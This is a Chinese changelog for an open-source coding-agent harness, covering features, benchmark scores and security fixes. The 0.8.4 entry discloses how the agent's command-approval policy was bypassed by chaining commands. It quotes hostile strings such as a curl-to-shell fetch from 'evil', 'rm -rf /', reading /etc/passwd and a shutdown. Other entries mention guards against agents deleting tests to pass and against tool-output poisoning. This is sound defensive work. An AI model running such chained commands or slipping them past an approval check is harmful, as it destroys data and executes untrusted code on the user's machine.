# Changelog

所有显著变更都记录在此文件。

格式遵循 [Keep a Changelog](https://keepachangelog.com/zh-CN/1.0.0/)。

## [0.8.6] - 2026-11-21

本版把写码 harness 的一整层能力补齐（失败反馈、写盘安全、审计留痕、守卫与验证），
全部按「逐条搬功能性实现、保留本仓原有形态」处理：本仓仍是单体引擎 + `code-runloop` 原子，没有拆成多模块。

### 新增
- **跑分与验证**：`verifier.py`（独立复审 diff，fail-closed）、`mutation.py`（变异抽样，等长变异会清 `__pycache__`）、`passk.py`（pass^k 口径）、`failclass.py`（9 类失败分类 + 按类给动作建议）。
- **写盘安全**：`fslock.py` 跨进程文件锁；`tools.write/edit` 支持 `expect_sha` 冲突检测（别人刚改过就拒写），快照与回滚。
- **审计与作业**：`run_journal.py`（`seq` 唯一、并发加锁、凭据脱敏）、`lease.py`（按路径租约）、`jobs.py`（`--async` / `--status`）、`--budget-tokens`（超限中止，`failure_class=budget`）。
- **守卫**：`shortcut_guard.py`（删测试 / 少断言 / 加 skip / `assert True` 一律判「改考卷」）；工具观测投毒告警接进回喂。
- **精度层（run_loop 内）**：观察遮蔽、历史折叠、失败教训台账、重复改动熔断、先红后绿（`require_transition`）、**不收敛早停**（同一 DoD 失败项集合连续 3 次未变即停，`failure_class=no_convergence`）。
- **失败要点抽取** `render_digest.py`：此前 `run_loop` 引用了这个模块但仓库里没有，`import` 落到 `None`，失败摘要一直是空的（静默降级）——现补上实现。
- **工具**：`tools/export_tool_schema.py`（导出 169 个能力的 JSON Schema）、`tools/ownership_check.py`（改动归属核对）、`tools/harness_eval.py`（跑全部探针记分）、`capabilities/review/checklists.py`（缺陷/边界/安全三类清单）、`machine_profile.py`、`parallel.py`（git worktree 并行，文件交集直接拒）。
- **探针**：`tests/probes/` 下 33 个探针（本仓只放能跑的；母体独有的单写者口径等未搬）。

### 修复
- `agent_runtime.describe()` 补 `capability_count`，此前外部读到的能力数恒为 null。
- `mcp_guard` 自检从 `assert` 改显式 `raise`：`python -O` 下断言会被跳过，安全检查的自检不能靠 `-O` 开关决定跑不跑。
- `mutation._run` 去掉 `shell=True`（命令用 `shlex` 切成 argv），与本仓「零命令注入面」的门一致。

### 验证
- `pytest -q`：349 passed（与升级前同数，无新增失败）。
- `tests/probes/`：33 个探针全绿（含 `probe_no_convergence` 10/10、`probe_runloop_red_green` 4/4、`probe_write_safety` 6/6、`probe_run_journal` 5/5、`probe_async_jobs` 4/4）。
- 说明：探针默认不进 CI（单次约 2 分钟），需要时 `for f in tests/probes/probe_*.py; do python "$f"; done` 手动跑。

### 未同步（有意保留差异）
- 母体把引擎拆成 `engine_*.py` 十来个模块、`agent_runtime`/`codeagent` 重写：属产品形态差异，本仓维持单体引擎。
- 母体专有件不进本仓：本机模型门控、内部配置中心、跑分夹具（`bench/`）、内部文档、领域原子库。
- 母体独有的「单写者」口径（`code-implement` 降级为薄壳）不适用：本仓 `code-implement` 就是真引擎。

## [0.8.5] - 2026-11-11

本轮把「原子能力图谱」从一个脚本变成 CI 硬门，并清掉一批「看不懂就报成功」的静默路径；不改审查规则的行为。

### 新增
- **原子能力图谱**（`atoms_graph_core.py` + `config/atoms_graph_baseline.json` / `atoms_entries.json` / `atoms_signatures.json`）：组合链可从代码反查，写死的组合与漏声明在 CI 报红。
- **`code-explore` 原子**：代码探查（结构 / 调用 / 链路），提供 `code.explore` 能力。
- **契约总账**（`config/contracts.json` + `engine_struct_contract.py`）：manifest 声明与能力签名双向对账，缺函数或形参不一致直接判不通过。
- **空结果门**：审计类工具对「什么都没审」不得报成功。

### 修复
- 结构契约缺 `check_source`，引擎两处校验路径真实跑到是 `AttributeError` 并被 fail-open 吞掉（表现为门静默不生效）→ 补回该函数并让 `check_file` 委托它，副本只保留一份实现。
- `ok=false` 未反映到 CLI 退出码。
- 图谱扫描读不了的文件不再静默跳过；G15 漏掉「关键字传链」的写死组合（变异测试发现）。
- 空结果门两处真红：`project.load` 只收 `*.py`，纯 JS 项目与空目录都回「正常」——
  改为与审查层同一套覆盖口径（`audit_scan.collect` / `coverage`），清单为空一律
  「未审」（`ok=false` + `code=NO_FILES`），结果带覆盖度。
- 宪法门 P0 误报：样例值识别补 `placeholder` / `test-key` / `sample_key` 三个词
  （补规则而不是改测试迎合门）；15 条结构性越限逐条登记例外并写明拆开的代价。

### 其它
- 隐私：公开文档里的内部知识库路径清掉，客户评审文档挡在库外；写码原子描述里的本机旧引擎路径换成中性说法。
- 内核按宪法门拆小（`_atom_block` cc=14 → 三段渲染；chain 接口收成 ctx）。
- CI 接入三道门：静默吞错 / 契约总账 / 运行时依赖。


## [0.8.4] - 2026-10-23

本轮是一次安全加固 + 版本口径统一，不改任何审查规则的行为，存量结论不受影响。

### 修复（安全）
- **审批策略被命令链绕过**（`approval_policy.py`）：规则对整串做 `fnmatch`，而 allow 规则多为前缀通配
  （`echo*` / `ls*` / `cat*`），因此 `echo hi && rm -rf /` 整串命中 allow 被判 benign，deny 规则匹配不到整串；
  而执行侧是 shell，`&&` 之后确实会跑。实测同类绕过：`ls && curl http://evil/x | sh`、
  `git status && shutdown -h now`、`echo $(rm -rf /)`、`cat /etc/passwd && rm -rf /` 全部放行。
  现按 `&&` / `||` / `;` / `|` / `&` / 换行 / `$()` / 反引号切成子命令（引号内的分隔符属字面量，不切），
  **整串与逐段都判，取最严**（deny > ask > default > allow）。单命令走原路径，行为与修改前一致。
- **两处真实 `shell=True`**：`agents/code/code-runloop/tools.py`（命令串来自 LLM 工具参数）、
  `lab/debug_orchestrator.py`（测试命令来自调用方）。均改为参数列表 `shell=False`，
  用 `shlex.split(posix=False)` 保留 Windows 反斜杠路径；含 shell 元字符时明确拒绝并给出理由，
  不再静默当字面量传参造成"假执行"。
- **密钥名路径穿越**（`agents/secrets/secret-vault/main.py`）：原来只替换 `os.sep`，Windows 上名里的 `/`
  不被替换，`os.path.join` 会顺着 `/` 逃出 vault 目录；绝对路径可直接覆盖 vault_dir。现统一处理
  `/`、`\`、NUL，并加 realpath 兜底；`_load` 改用 `with open`，不再泄漏文件句柄。
- **安全测试白名单冒充全仓**（`tests/test_security_hardening.py`）：`test_no_shell_true_in_subprocess_calls`
  原是 7 个文件的硬编码白名单却宣称"全仓"，上面两处 `shell=True` 正因在名单外而长期没被发现。
  现改为递归扫全仓（排除 `.git` / `tests` 等），并补上 `check_call` 口径。

### 修复（工具链）
- **代码宪法门存量台账永远读不到**（`scripts/constitution_gate_changed.py`）：脚本用 `io.open` 却没有
  `import io`，`NameError` 被 `except` 吞掉，`load_baseline()` 恒返回空，导致 `waived` 恒为 0、
  所有存量越限都被当成"本次新引入"报红。改用内置 `open` 后存量正确识别（22 条）。

### 变更（版本口径统一）
- 顶层版本 `0.8.3` → `0.8.4`，`version.py` / README 正文 / README 徽标 / 本文件顶部条目四处一致。
- 四个原子的 `main.py` 版本号与 `manifest.json` 对齐（`describe()` 上报的就是 `main.py` 的 `version`，
  原先上报值偏低）：`guard` 0.1.0→0.2.0、`dep-scan` 0.1.0→0.2.0、`code-fuzz` 0.1.0→0.2.0、
  `process-sandbox` 0.2.0→0.3.0。均以 manifest 为准——manifest 与 `registry.json` 本来就一致，
  且 `provides` 声明的能力在代码里全部真实实现。
- 新增 `tests/test_version_consistency.py`：把上述口径变成断言（顶层四处一致 + 每个原子
  `main.py` 与 `manifest.json` 一致），以后漂了 CI 直接红，不再靠人肉同步。

## [0.8.3] - 2026-10-16

本次把本地母体 2026-10-15 的一轮重构同步进开源树：口径统一 + 复杂度收口 + 一处真修复。
只搬**结构性改动**，母体内部件（内部门、内部原子规格、内部台账）照旧不进公开树。

### 新增
- **审查台：不写代码的人也能一键出「能不能放行」的结论**（面向外包交付验收 / 甲方审查场景）
  - 新增 **放行判定（质量门）**：报告顶部给出 放行 / 有条件放行 / 不放行 / 无法判定 四档，
    条件是**硬门槛** —— `P0 = 0`（critical 级缺陷/漏洞）+ 全部原子执行成功；**不给 P1/P2 设任意条数阈值**
    （对存量代码设条数阈值等于制造噪声判决），P1 只计数并在"放行前需处理"里列出。
    原子没跑成时判「无法判定」而不是默认放行。做法参照 SonarQube 的 Quality Gate。
  - 新增 **SARIF 2.1.0 导出**（`/api/report/<id>.sarif`，业界标准格式，可被 GitHub Code Scanning、
    VS Code 直接消费），与原有 HTML（自包含）/ Markdown 并列；界面加「导出 SARIF」按钮。
  - 新增 **`启动审查台.bat`**：Windows 双击即起界面并打开浏览器；把要审的文件夹拖到 .bat 上即指定目标目录。
  - 修复 **目录目标全部失败**：`code-review` / `security-scan` 这两个原子只吃文件路径，
    传目录会 `PermissionError` 让整节 FAIL。现在目录目标按路径序逐文件审查（默认前 40 个 `.py`，
    上限即上限，**报告里如实标注覆盖率**，未覆盖部分写明"不在本次结论内"）；`security-scan` 走其
    目录能力 `security.project`。
  - 修复 **`method-impact` 章节永远失败**：报告调用的是 `impact.analyze`，而该原子 manifest 里
    声明的能力是 `impact.method`（声明-实现不一致），改用正确能力名。
  - 修复 **严重度归一失真**：各原子实际词表是 `critical/major/minor`，旧映射把 `critical` 记成 P1、
    把 `minor` 也记成 P1，导致 P0 永为 0、判定恒为"放行"。现按 critical→P0 / major→P1 / 其余→P2。
  - 新增单测 `tests/test_report_gate_sarif.py`（13 项）：判定四档、P1 不拦截、证据不全不判放行、
    SARIF 结构/级别映射/指纹稳定性/路径斜杠、目录逐文件与覆盖上限。
- **轮数默认 5 → 8 + 失败要点结构化回喂（H2）**：HumanEval 164 题（官方题集，`HumanEval.jsonl.gz`
  sha256 `b796127e…979ef`）同口径实测四臂：one-shot 153/164 = 93.29%；`max_iter=6` 139/164 = 84.76%；
  **`max_iter=8`（H1）156/164 = 95.12%**；**`max_iter=8` + 结构化反馈（H2）162/164 = 98.78%**。
  配对交叉：H1 相对 `max_iter=6` 是 +17 题得救 / 0 题变差；H2 相对 H1 是 +6 题得救 / 2 题变差。
  结论是「6 轮是预算不够，不是策略错」；仍受步数/墙钟/token 三重预算约束，更长的任务由派活方显式传 `max_iterations`。
  库内 `DEFAULT_MAX_ITER` 与 `run_loop` 签名默认同步为 8；H2 把失败测试名/断言行/异常行结构化成
  「失败要点」（最多 8 条）放在原文之前回喂下一轮，不再只丢一大段 stdout。
  ⚠️ 口径提醒：该分数用的测试集是官方 HumanEval 裸题，**不能与榜单上 87~89 那一档直接比高低**；
  要真对标得换 EvalPlus 的加固测试重跑（见下方记录）。
  数据出处：内部跑分记录（2026-10-15 四臂对比），未随仓库发布。
- **加固测试（EvalPlus / HumanEval+）复核**：把上面两臂的产出直接丢给 EvalPlus 官方加固题集判分
  （同一批代码，不重跑模型）：A 臂 base **93.9%** → 加固档 **89.6%**；H2 臂 base **98.2%** → 加固档 **93.9%**。
  两臂都掉 4.3 个点，说明裸题分里有一部分是「只过样例」，加固档才是可对外说的数。H1 臂未复测（其产出目录被覆盖，需重跑）。
  复跑方式（本机已实测）：专用 venv + `EVALPLUS_MAX_MEMORY_BYTES=-1`，Windows 下还需给 `evalplus` 补一个
  `time_limit` 垫片（官方实现用 Unix 的 `signal.setitimer/SIGALRM`，Windows 上每题都假失败）。**别把 Windows 上的 0.000 当分数。**
- **智能体级（Aider Polyglot · python 子集 34 题）**：pass@1 = **88.24%（30/34）**，20.2 分钟跑完，
  平均 37.1 s/题、5.18 轮；跑完由独立复判（`pytest` 官方测试）认定，自报与复判 0 差异。
  口径与逐题记录见内部跑分记录第九节（未随仓库发布）。
  范围说明：本机开发工具链只有 Python，故智能体级口径定为 Python 单语言子集，不扩到 225 题全语言；
  **不要把这个数与 Aider 榜的 225 题全语言号并排**。

### 修复
- **`agents/guard/guard/harness_guard.py`**：`_read` 读产物改为瞬态失败重试一次。
  Windows 下刚写出的文件会被索引/杀软短暂占用，单次读失败会把「文件明明写好了」误判成
  `not_probe` 不通过（实测偶发假红）；重试仍读不到才按真失败处理，不静默放行。

### 变更（与母体同步的结构性重构）
- **静默吞异常口径统一**：全树补 `# fail-open: <为什么可以吞>` 标注（本次 95 处），
  让「故意吞」与「漏吞」在代码里可分辨。
- 复杂度收口：把若干超长函数拆成编排 + 小函数，或改成表驱动，行为不变。
  涉及 `agents/codereview/*`、`agents/code/code-runloop/*`、`agents/test/code-test/*`、
  `agent_loader.py`、`complexity.py`、`dep_scan.py`、`method_impact.py`、
  `lab/chat_router.py`、`lab/report_gen.py`、`lab/web_viz.py`、`lab/atom_runner.py` 等。
- 口径与产物对齐：登记表/文档与运行时口径统一，能力面不变。
- 说明：母体侧「能力调用前钩子 + 步骤级 verifier 接进 `run_capability` 主路径」这一处**本版未同步**。
  本仓库的 `run_capability` 保持原样（开源版不接本机判决口），该接线在本仓库实测会让 28 项单测与
  evals 变红，故不并入；`_hook_before` / `_step_refusal` 两个助手仍随库保留备用。

## [0.8.2] - 2026-10-15

### 新增
- **编排前复杂度闸** `agents/model/complexity-gate/`（能力 `model.assess_complexity`）：
  长链编排之前先判「这活要不要拆」。规则层零模型调用；规则判不了则保守判复杂并如实标 `degraded`，
  不假装判断成功。与 `model-fallback`（判意图）互补：那个管「这句话是什么意图」，这个管「这活要不要拆」。
- **外部 CLI 子代理链** `agents/subagent/cli-providers/`（能力 `subagent.providers/probe/dispatch`）：
  探测本机装着的代码 CLI，按降级链取第一个可用的派活，拿统一信封回来；provider 表可用环境变量覆盖，
  不硬编码路径；派活失败 / 超时 / 无可用 provider 一律如实返回 `degraded`，输出有上限截断。

### 变更
- 原子数 39 → 41，能力数 161 → 165；README / docs / 架构图口径同步。
- 代码宪法补 L6/L7（测试质量；修 bug 先有红命令），`scripts/verify_code_constitution.py` 的评审条文完整性检查同步扩到 L1..L7。
- 实测：`python codeagent.py status --json` → **41 原子 / 165 能力**，`degraded=[]`、`conflicts=[]`。

## [0.8.1] - 2026-10-05

### 修复
- 清掉源码与测试里遗留的内部字样：内部目录名（`agents/code/code-runloop/llm.py`）、内部项目名（`agents/test/code-test/main.py`）、母体模块名（`code_constitution.py`、`scripts/constitution_gate.py`、`tests/test_code_constitution.py` 里的 `engine_llm` 改成本库真实模块名 `code_agent_engine`）。
- 浏览器冒烟原子缺可选依赖 `websocket-client` 时明确报错（此前是底层 `ImportError`），不静默失败。

### 文档
- README 补四块：**调用方式**（命令行 / 进程内 `run_capability` / Lab 界面）、**接线方式**（原子目录与 manifest、`registry.json` 加载顺序、六条组装链、接单线、三道账）、**依赖**（核心零第三方 + 可选依赖清单）、**代码宪法**（三层结构、三处注入、执法者与基线台账、改法）。
- 纠正依赖说法：核心零第三方依赖，一个原子需要可选包 `websocket-client`；新增 `requirements-optional.txt`。

### 验证
- 宪法接线门 29 项断言全过；只判本次改动的宪法门通过；全量单测通过；CI 见 Actions。

## [0.8.0] - 2026-10-05

### 接单线（新增）+ 代码宪法收口

- 新增 `scripts/intake_poll.py`：**接单线**——轮询任务队列（`docs/intake/tasks.md`，可用 `CODEAGENT_INTAKE_QUEUE` 覆盖），
  领单 → 两条执行路：**显式能力链**（任务块里声明 `能力链:`，逐条走运行时，多能力审计/测试串用这条）或规则层选链（`dispatch.chain_select`）落回 `code.runloop`；回写 `Status` 与结果段；幂等、带锁、不做 git push。
- 新增 `scripts/constitution_gate_changed.py`：**只判本次改动**的宪法门（存量走 `config/constitution_baseline.json` 基线台账），
  取不到基线时明确报"不判"，不假装通过；CI 已接这一步。
- 修 `scripts/constitution_gate.py`：夹具前缀约定（`bad_sample*`）此前交给 `fnmatch` 等于**永不生效**，夹具被当违规报出。
- 修 `scripts/verify_code_constitution.py`：违规样本改名（原名撞夹具前缀会被整份排除 ⇒ 断言假红），并补 ⑦d 断言锁住该约定。

## [0.7.14] - 2026-10-02

### 代码宪法：按功能性分层收口

五层各对应一个消费者，规则不重复、不孤儿：

| 层 | 谁消费 | 内容 |
|---|---|---|
| 写时层 | 写码路径常驻（系统提示 + 常驻核心） | P0 五条 + C1/C3/C4/C5/C6（"写成什么样"） |
| 判定层 | `scripts/constitution_gate.py` 机械判定（零上下文成本） | 死码/静默失败/占位/凭据/行数/参数/嵌套/复杂度阈值 |
| 评审层 | 评审路径注入（`review.py` 审查系统提示） | L1..L5 + 交付前自检 + 例外核账 |
| 例外层 | 写时登记 `# 宪法例外: <理由>`，评审时核台账 | "更简单做不到"才放行 |
| 元层 | 文档维护约定（不注入） | 改条文/改阈值/预算上限/归档 |

- 常驻核心补"判定层"指引：明说 P0/P1 由门机械判定、门红了修到绿、**不许改门或降阈值**。
- 接线门新增两条分层断言：两层无重复条文、写时层须指明判定层。

## [0.7.13] - 2026-10-02

### 修：接线门引用错了模块名

0.7.12 同步接线门时带进了母体的模块名（engine_llm），本库应为 code_agent_engine。
本次修正，接线门在本库恢复可跑（26 项断言全过）。

## [0.7.12] - 2026-10-02

### 代码宪法按层加载：评审条文真正接上

- 装载器新增按层读取：`review_text()` / `inject_review()`（缺标记即报错，不静默少一层）。
- 评审路径（`review.py` 的 LLM 审查系统提示）注入评审条文 L1..L5 + 交付前自检 + 例外机制；
  写码路径仍只带常驻核心（实测不含 L1..L5）。
- 接线门把"评审条文齐全、评审路径真注入、两层不重叠"从"暂不检查"改成必须检查。

## [0.7.11] - 2026-10-02

### 补漏：加回"一次只做一件事"一条

v3 去重时把"一次只做一件事 / 无关文件零改动 / 不顺手改格式 / 重构与功能变更分开 / 新依赖默认 0"
连同重复部分一起删掉了（属错删）。本次补回常驻核心，断言列表同步。

## [0.7.10] - 2026-10-02

### 代码宪法 v3：去重 + 分级（写码路径上下文减半）

- **去重**：删掉与系统提示"极简阶梯 + 禁去绿捷径"清单重复的条文，同一件事只说一处。
- **分级**：宪法拆成"常驻核心"（注入写码路径）与"评审条文"（只在评审/复核时用），
  常驻正文从 1622 字降到 **814 字**（约 -50%）；真跑闭环每轮少带约 800 字。
- **判定项一条没少**：执法者判的还是这些，阈值仍单点在 config/constitution_thresholds.json。
- 接线门与用例同步到 v3 口径（常驻核心断言 P0 五条 + C1/C3/C4/C6；评审条文断言 L1..L5 且不在写码路径里）。

## [0.7.9] - 2026-10-02

### 脱敏：清掉本机环境信息

- 全库替换本机环境相关标识：本机采样模块名、采样目录环境变量、本机判决模块名、内部记忆库环境变量名
  与文件名，以及本机绝对路径；对外统一说"外部采样目录""外部记忆库（经环境变量配置）"。
- `agents/memory/code-memory/external_mem.py` 定名（原文件名里带内部产品名），引用同步更新。
- 功能不变：212 条测试全过。

## [0.7.8] - 2026-10-02

### 补上：沙箱、审批、文档草案的测试

- `tests/test_codex_borrow_atoms.py`：补 7 条——沙箱拒绝高危命令、Windows 高危命令被拦、
  匹配前先归一绝对路径、审批策略的拒绝/升级重试/人工确认与拒绝缓存、上下文预算真的被强制执行。
- `tests/test_optimization_p0_atoms.py`：补 3 条文档草案用例——能力已注册可调用、
  有标记的托管块不许手改、没有标记的文档不建议重写。

## [0.7.7] - 2026-10-02

### 修复：0.7.6 误带本机专属代码

0.7.6 提交时文件是 CRLF 换行，我按 \n 匹配没删干净，把本机专属的两段（数据采集旁路、
本机分诊门）连同调用点一起带了进去。本次真正移除，主流程不受影响。

## [0.7.6] - 2026-10-02

### 补上：运行时的步数上限与成本记账

- `agent_runtime.py`：跑链时带步数/重复动作/模型调用上限，超限如实停机；每一步记账
  （步数、模型调用、工具调用、估算 token、耗时），可导出给成本回归比对。
- 新增 `cost_ledger.py`（纯标准库）：成本账本读写与两次运行的可比性判断——提示措辞、
  编排链、努力档、模型任一不同就报"不可比"，不硬比出一个好看的结论。
- 开源版**不含**本机数据采集旁路与本机分诊门（两者都要挂本机环境，属外部依赖），
  相关调用点已移除，主流程不受影响。

## [0.7.5] - 2026-10-02

### 补上：对话入口的意图缓存 + 文件定位边界测试

- `lab/chat_router.py`：常见意图缓存（命中过的问题不必每次再问一遍模型）；回答里带上命中的意图。
- `tests/test_fs_locate_boundary.py`：补一条文件定位边界用例。

## [0.7.4] - 2026-10-02

### 补上：测试脚手架与代码审查的两处改进

- `test_harness.py`：跑目标函数时把它自己的 stdout/stderr 收走（`_quiet_call`），
  免得目标脚本里的 print 冲掉调用方的 --json 输出；加载目标模块时把所在目录临时插进 sys.path，
  同目录的兄弟模块才 import 得到（用完再摘掉）。
- `review.py`：SQL 注入风险除了报问题，还报出命中的行号（`_sql_hit_line`）。

## [0.7.3] - 2026-10-02

### 补上：原子入口导入共用、数据库连接可关闭

- `agent_loader.py`：把"导入原子入口模块"抽成 `import_entry()`，校验器和加载器共用这一份，
  避免两处各写一套导致行为不一致；加载失败的原子额外记录原因（`degraded_reasons`），
  不再只有一个名字看不清为什么没加载起来。
- `lab/history_db.py`：补 `close()`。Windows 上不关 sqlite 连接会占着文件，临时目录删不掉。

## [0.7.2] - 2026-10-02

### 修复：归档后历史读不到

- `agents/memory/event-log/main.py` 的 timeline / replay 原来只读主文件，归档（`_archive/<session>-<起>-<止>.jsonl`）
  里的历史看不见。现在改为主文件与归档段合并后按编号排序再返回（实测：把 3 条事件移进归档段后，
  timeline 仍能看到 3 条、replay 仍能还原状态）。

## [0.7.1] - 2026-10-02

### 修复：事件账本并发写入、验收命令用错 Python

- **事件账本并发写入会丢数据**：`agents/memory/event-log/main.py` 原来先数一遍文件行数再追加
  （`seq = len(read_lines(path)) + 1`），多进程同时写会撞编号、丢记录，而且每写一条都要读整个文件。
  现在改用 `atomic_base.exclusive_file_lock` 加锁，编号改为只读文件尾部（实测 4 进程各写 25 条：
  修前落地 76 行、编号只有 27 个唯一；修后 100 行、编号 1..100 全唯一）。
  `atomic_base.exclusive_file_lock` 一并加入本库（纯标准库，Windows 用 msvcrt，Linux/macOS 用 fcntl）。
- **验收命令用到了 PATH 上的 Python**：`agents/code/code-runloop/run_loop.py` 的默认验收命令写的是
  `python -m pytest`，会落到 PATH 上那个 Python（可能没装 pytest），导致验收永远失败。
  现在改用当前解释器（`sys.executable`），py_compile 两处同样修掉。

## [0.7.0] - 2026-10-02

### 代码宪法：写码硬口径 + 阈值管理 + 执法者

- **代码宪法（强宪法 P0 / 重核心 P1 / 轻外围 P2）**：把"代码极简"落成可判定条文——P0 五条（死码=0、静默失败=0、
  占位/空壳=0、真跑才算完成、不可信输入与安全默认）机器可判；P1 六条按**阈值**判（函数≤50 行、参数≤5、
  嵌套≤3、圈复杂度≤10…）；P2 五条只作提示。条文带"怎么算达标"，不是漂亮话。
- **两条写码路径都注入**：`code_agent_engine.PONYTAIL_SYSTEM`（单发写码）与
  `agents/code/code-runloop/prompts.build_system_prompt()`（真跑闭环）；宪法是**单一真相源**
  （`docs/代码宪法.md` 的 BEGIN/END 标记之间），代码里不另抄一份。
- **阈值单点**：`config/constitution_thresholds.json`；文档与阈值的一致性由门核对，防两边漂。
- **执法者**：`scripts/constitution_gate.py`（量 P0/P1，越限即红；确有理由写 `# 宪法例外: <理由>` 登记放行）；
  `scripts/constitution_survey.py`（全仓体检 + 基线趋势）；`scripts/verify_code_constitution.py`（接线门，含"门真会咬"的自证）。
- **不静默失败**：宪法缺失/标记缺失/超预算一律**抛错**，`inject_or_mark` 退化为**显式缺失标记**，绝不静默少注入一段。
- **门自身的判据也按证据收敛**：排除 `__future__`/`# noqa`/抽象方法桩三类假阳性；"疑似死定义"跨文件证不了 → 降为提示；
  夹具排除走 `.constitutionignore`（内置 `bad_sample*` 约定）。

### 验证
- `scripts/verify_code_constitution.py`：**25 项断言全过**（文件/标记/预算/两路径注入/幂等/缺失必抛/阈值一致/门真会咬）。
- `tests/test_code_constitution.py`：9 项（含阈值-文档一致性）。
- 咬合测试：干净样本 PASS(exit 0) / 违规样本 FAIL(exit 1)，逐类报出（死导入·静默吞错·占位·空壳·明文凭据 / 参数·嵌套·复杂度）。
- **A/B 简单对照**（n=1/臂）：4 个单文件任务里 1 个明显不同（带宪法 9 行 vs 不带 49 行），其余 3 个看不出差别；
  口径与全部证据见 `docs/_review/`。**结论只到"有信号"，不宣称能力已涨**。

## [0.6.1] - 2026-09-23

### 与母体对齐到同一口径 + 边界修复
- **口径对齐**：补齐 3 个核心原子（`event-log` / `secret-vault` / `session`），本库现为 **39 核心原子 / 165 能力**（Lab 加载 41 = 39 核心 + 2 扩展），与母体完全一致；前端与后端接线文件逐字节相同（单一真相源在母体，本库单向同步）。
- **仓库只保留 Lab 一个前端**（`web/` 已在前一版移除）：它同时是「用预设·点一下就跑」与「自己组装·拖拽搭流程」的入口。
- **16 套预设编排（不再有"单原子卡"）**：全量代码审查 / 快速体检 / 修 bug / 写新功能 / 测试补强 / 影响面分析 / 重构精简 / 质量闸门 / 交付验收 / 按任务自动选链 / 深挖 Bug 根因 / 自我进化 / 外部工具·模型分工 / 前端冒烟 / 长任务续跑 / 上手新项目。每张卡 = 一条完整多阶段编排（并行分支 + 按需循环/门控 + 交付），覆盖 41 原子 / 165 能力零遗漏。
- **画布**：按依赖自动布局（主干从左到右横排、并行原子竖着叠、宽扇拆子列）；绘图区自适应内容 + 更大的节点与字号；循环以橙色虚线反馈弧画出（回环看得见）。画布标题栏「编排图」下拉可载入任一套编排或空白自搭，运行名跟随所选编排。
- **边界修复（真机端到端抓出）**：`deliver.report` 缺 `chain`/`outputs` 时不再把整条编排判红——容器型入参缺省即为空（如实表示"没有上游输入"，不猜测拼装）；交付原子的能力签名同步给出默认值。
- **不静默失败**：载入某套编排失败会在画布上显示真实原因（画布保持原样），选择器里单张卡构图失败也不影响其它卡。

### 验证
- 真机端到端（Lab 8098，单进程干净实例）：代码审查 ✅ → 安全扫描 ✅ → 死代码 ✅ → 门控放行 ✅ → 交付报告 ✅，`ok=1`；且**故意不提供** `chain`/`outputs`，边界容错同时验证。
- `pytest -q` 全量；门 `tests/test_capability_consistency.py` 与 `tests/test_security_boundary.py` 一致通过；按 CI 同法做干净检出对等验证。

## [0.6.0] - 2026-09-23

### 单一前端：删掉第二套前端，Lab 成为唯一入口（点一点用预设 / 拖一拖自己搭）
- **删除 `web/`（最小运行前端 + 其 REST 服务）**：原有 9 个动作（status/review/test/chain/guard/evolve/project/git/evals）不再有独立前端，全部并入 Lab，能力一个不丢（`lab/web_viz.py` 的动作口 + 门内白名单校验）。
- **Lab 新增「预设模式」（默认首页）**：11 张预设卡（全量审查 / 快速体检 / 修 bug / 写新功能 / guard 链 / 自动选链 / 黑箱调试 / 交付验收 / 题集评测 / Git 巡检 / 空白画布自己搭），点一下即跑；卡片显示真实「上次结果」，运行时右侧逐步 ✔/⏳/○ 变亮，结果统一落一处（含失败原因）。
- **Lab 组装模式更顺手**：左侧原子「点一下就入编排」并按顺序自动串线（也可拖拽/连线/改参）；预设与组装不割裂——卡片点「✎ 改图」把整张图铺到画布再改。
- **API**：新增 `POST /api/action`（单步动作口，与 git 只读同源）。未知动作 / git 写动作 / chain 缺任务均明确拒绝，不静默。
- **接线同步**：`examples/codeagent_toolkit.http_tool` 与 `examples/web_api_client.py` 改连 Lab（`127.0.0.1:8087`，`/api/action`）；README / INTEGRATION_GUIDE 改为 Lab 单前端说明。
- **门改造（只加不松）**：门由「扫 `web/server.py` 命令面」改为「扫 `lab/web_viz.py` 动作口」（需与白名单一一相等 + `run_action` 执行体存在）；安全边界测试改为离线断言 `lab_config.resolve_target` 的越界拒绝 + 动作口白名单（**新增**未知动作 / git 写动作 / chain 缺任务三项拒绝断言）。

### 验证
- 门：`scripts/verify_capability_consistency.py` / `tests/test_capability_consistency.py` 全绿；`tests/test_security_boundary.py` 8 项全过。
- 真机：Lab（8087）预设卡真跑（全量审查 15 节点图 / 快速体检 2 步 / 题集 / git 等），逐步进度与结果区均真实更新；组装模式点原子自动入图 + 自动串线实测通过；零 JS 报错。

## [0.5.0] - 2026-09-23

### 与母版能力同步（11 个原子升版/入册 + 运行前端 11 预设 + 题集）
- **原子 34 → 36、能力 118 → 145**（`codeagent.py status --json` 实测：`degraded=[]`、`conflicts=[]`）。
- 升版：`code-test` 0.3.0（+`test.project` 项目级验收）、`code-runloop` 0.3.0（+`code.patch`）、`command-approvals` 0.2.0（+`approval.orchestrate`）、`context-compact` 0.5.0（+6 能力，预算**真裁到预算内**）、`code-dispatch` 0.4.0（+3 能力）、`doc-freshness` 0.2.0（+`doc.draft`）、`guard` 0.2.0（+3 能力）、`mcp-client` 0.2.0（+`mcp.guard`）、`model-fallback` 0.2.0（+4 能力）、`process-sandbox` 0.3.0、`task-state` 0.2.0。
- 同步支撑模块：`capability_scope.py`、`mcp_guard.py`、`context_harness.py`、`chain_selector.py`、`verify_gate.py`、`cascade_router.py`、`harness_guard.py`，并更新 `approval_policy.py` / `doc_freshness.py` / `security_scan.py`。
- **脱敏**：`llm.py` 的 key 兜底路径与提示不再指向内部目录（改用 `~/.codeagent/.env`）；`task-state` 注释去掉内部名。新增文件内部名复扫 = 0。
- **文档计数统一**：README / ATOMS_GUIDE（索引表 16 → **36 行**（+`git-ops`））/ INTEGRATION_GUIDE / PROMOTION / CAPABILITY 全部归 36 原子 / 165 能力；新增 `docs/POSITIONING.md`（与开源生态的真实对照：8 个编码代理类 + 20 个质量治理工具类，优势 8 条 / 短板 6 条逐条显性）。
- **新增门** `tests/test_capability_consistency.py`（7 项：registry 自洽 / README 计数 / 白名单文档计数 / 指南索引集合 / 前端中文名覆盖 / server 命令白名单 / 分辨力自检）——**上线即抓出多处真实不一致**（指南 3 处计数、CAPABILITY.md 与前端中文名表各 1 处），已修。
- **新增原子 `git-ops` 0.1.0**（`git.status/diff/log/commit/branch`；只做日常操作，**不暴露 `push`/`reset --hard`/`force`**，`commit` 为受控写）→ 原子 **36**。
- **题集 + 运行前端同步**：`evals/cases/*`（10 题，按 `pass^k` 口径）+ `scripts/run_evals.py` / `scripts/verify_evals.py`；用例路径改**相对仓库根**（跨机可移植）；`web/` 运行前端同步为 **11 个预设动作**（新增「运行 git / 运行项目验收 / 跑题集」）。

### 验证
